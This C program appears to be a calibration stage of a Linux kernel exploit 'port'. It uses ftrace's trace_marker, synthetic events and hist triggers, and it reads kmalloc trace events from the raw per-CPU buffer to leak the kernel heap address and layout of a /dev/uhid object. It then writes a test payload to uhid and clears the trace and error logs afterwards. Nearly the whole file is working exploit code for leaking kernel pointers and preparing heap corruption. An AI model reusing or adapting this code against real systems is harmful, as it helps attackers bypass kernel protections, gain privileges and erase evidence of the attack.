/* calib_f171.c - safe calibration for UNNUM-769c f171 port (no OOB writes).
 * Checks trace_marker event sizes, synth/hist parser acceptance and uhid
 * kmalloc leak layout (req=9264 alloc=16384, input_buf at obj+0x50).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

#define TR "/sys/kernel/tracing"
#define TCPU 7

static int write_append(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd < 0) { printf("open_append %s: %s\n", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s)); int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { printf("write_append %s rc=%zd e=%d\n", path, n, e); return -1; }
    return 0;
}
static int write_plain(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) return -1;
    ssize_t n = write(fd, s, strlen(s)); close(fd);
    return n == (ssize_t)strlen(s) ? 0 : -1;
}
static int read_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, sz - 1); close(fd);
    if (n < 0) return -1;
    buf[n] = 0; return (int)n;
}
static int stats(int fd, long *e, long *b) {
    char buf[512]; ssize_t n = pread(fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0) return -1; buf[n] = 0;
    char *p = strstr(buf, "entries:"); *e = p ? strtol(p + 8, NULL, 10) : -1;
    p = strstr(buf, "bytes:"); *b = p ? strtol(p + 6, NULL, 10) : -1;
    return 0;
}
static uint64_t parse_kmalloc(const uint8_t *raw, size_t len) {
    size_t off = 16; uint64_t found = 0;
    while (off + 4 <= len) {
        uint32_t hdr; memcpy(&hdr, raw + off, 4);
        unsigned tl = hdr & 0x1f, td = hdr >> 5;
        size_t evlen = 0, doff = 0;
        if (tl == 0) { if (off + 8 > len) break; uint32_t dl; memcpy(&dl, raw + off + 4, 4); evlen = (size_t)dl + 4; doff = 8; }
        else if (tl <= 28) { evlen = (size_t)tl * 4 + 4; doff = 4; }
        else if (tl == 29) { if (td == 0) break; if (off + 8 > len) break; uint32_t dl; memcpy(&dl, raw + off + 4, 4); evlen = (size_t)dl + 4; off += evlen; continue; }
        else if (tl == 30) { if (off + 4 > len) break; off += 4; continue; }
        else if (tl == 31) { if (off + 8 > len) break; off += 8; continue; }
        else break;
        if (evlen < 8 || evlen > len - off) break;
        const uint8_t *p = raw + off + doff; size_t plen = evlen - doff;
        if (plen >= 40) {
            uint64_t ptr, req, alloc;
            memcpy(&ptr, p + 16, 8); memcpy(&req, p + 24, 8); memcpy(&alloc, p + 32, 8);
            if (req == 9264 && alloc == 16384 && (ptr >> 48) == 0xffff) found = ptr;
        }
        off += evlen;
    }
    return found;
}
static void reset_cpu(int cpu) {
    char p[128]; snprintf(p, sizeof(p), TR "/per_cpu/cpu%d/trace", cpu);
    int fd = open(p, O_WRONLY | O_TRUNC); if (fd >= 0) close(fd);
}
int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    char b[4096];
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(TCPU, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) { printf("pin fail %d\n", errno); return 1; }
    printf("HELLO calib_f171 uid=%d\n", getuid());
    read_file(TR "/buffer_size_kb", b, sizeof(b)); printf("buffer_size_kb=%s", b);
    read_file(TR "/options/overwrite", b, sizeof(b)); printf("overwrite=%s", b);
    int on_fd = open(TR "/tracing_on", O_WRONLY);
    int mk_fd = open(TR "/trace_marker", O_WRONLY);
    char sp[128]; snprintf(sp, sizeof(sp), TR "/per_cpu/cpu%d/stats", TCPU);
    int st_fd = open(sp, O_RDONLY);
    printf("fds on=%d marker=%d stats=%d\n", on_fd, mk_fd, st_fd);
    char mbuf[4096]; memset(mbuf, 'A', sizeof(mbuf));
    reset_cpu(TCPU);
    pwrite(on_fd, "1", 1, 0);
    long e0, b0, e1, b1;
    stats(st_fd, &e0, &b0);
    ssize_t n1 = write(mk_fd, mbuf, 94);
    stats(st_fd, &e1, &b1);
    printf("marker94 write=%zd entries %ld->%ld bytes %ld->%ld delta=%ld (expect 116)\n", n1, e0, e1, b0, b1, b1 - b0);
    ssize_t n2 = write(mk_fd, mbuf, 88);
    long e2, b2; stats(st_fd, &e2, &b2);
    printf("marker88 write=%zd delta=%ld (expect 112)\n", n2, b2 - b1);
    reset_cpu(TCPU);
    stats(st_fd, &e0, &b0);
    ssize_t n3 = write(mk_fd, mbuf, 4018);
    stats(st_fd, &e1, &b1);
    printf("marker4018 write=%zd delta=%ld (expect 4044)\n", n3, b1 - b0);
    reset_cpu(TCPU);
    pwrite(on_fd, "0", 1, 0);
    /* synth + hist parser acceptance only (impossible pid filter, no trigger) */
    if (write_append(TR "/synthetic_events", "evf171 long[] st; char[] s") == 0)
        printf("synth add OK\n");
    else printf("synth add FAIL\n");
    if (write_append(TR "/events/kmem/rss_stat/trigger",
        "hist:size=128:keys=common_pid:v0=size*0+0x1000:v1=size*0+0x1000:"
        "onmatch(kmem.rss_stat).evf171($v0,$v1) if common_pid == -1 && member == 1") == 0)
        printf("hist add OK\n");
    else printf("hist add FAIL\n");
    read_file(TR "/events/kmem/rss_stat/hist", b, sizeof(b));
    printf("hist=[%.200s]\n", b);
    write_plain(TR "/events/kmem/rss_stat/trigger", "");
    write_append(TR "/synthetic_events", "!evf171");
    read_file(TR "/synthetic_events", b, sizeof(b));
    printf("synth_after=[%.120s]\n", b);
    /* uhid leak */
    read_file(TR "/events/kmem/kmalloc/enable", b, sizeof(b));
    int km_was = atoi(b);
    reset_cpu(TCPU);
    write_plain(TR "/events/kmem/kmalloc/enable", "1");
    pwrite(on_fd, "1", 1, 0);
    int ufd = open("/dev/uhid", O_RDWR);
    pwrite(on_fd, "0", 1, 0);
    printf("uhid open=%d errno=%d\n", ufd, errno);
    char rawp[128]; snprintf(rawp, sizeof(rawp), TR "/per_cpu/cpu%d/trace_pipe_raw", TCPU);
    int rfd = open(rawp, O_RDONLY | O_NONBLOCK);
    uint8_t raw[8192]; ssize_t rn = rfd >= 0 ? read(rfd, raw, sizeof(raw)) : -1;
    if (rfd >= 0) close(rfd);
    uint64_t obj = rn > 0 ? parse_kmalloc(raw, (size_t)rn) : 0;
    printf("raw read=%zd obj=%#llx\n", rn, (unsigned long long)obj);
    if (ufd >= 0) {
        uint64_t q[16]; memset(q, 0, sizeof(q));
        q[0] = 0xdeadbeef00000000ULL | 0xffffffffULL;
        errno = 0; ssize_t wn = write(ufd, q, 128);
        printf("uhid write rc=%zd errno=%d (%s)\n", wn, errno, strerror(errno));
        close(ufd);
    }
    write_plain(TR "/events/kmem/kmalloc/enable", km_was ? "1" : "0");
    reset_cpu(TCPU);
    write_plain(TR "/trace", "");
    write_plain(TR "/error_log", "");
    printf("CALIB DONE\n");
    return 0;
}
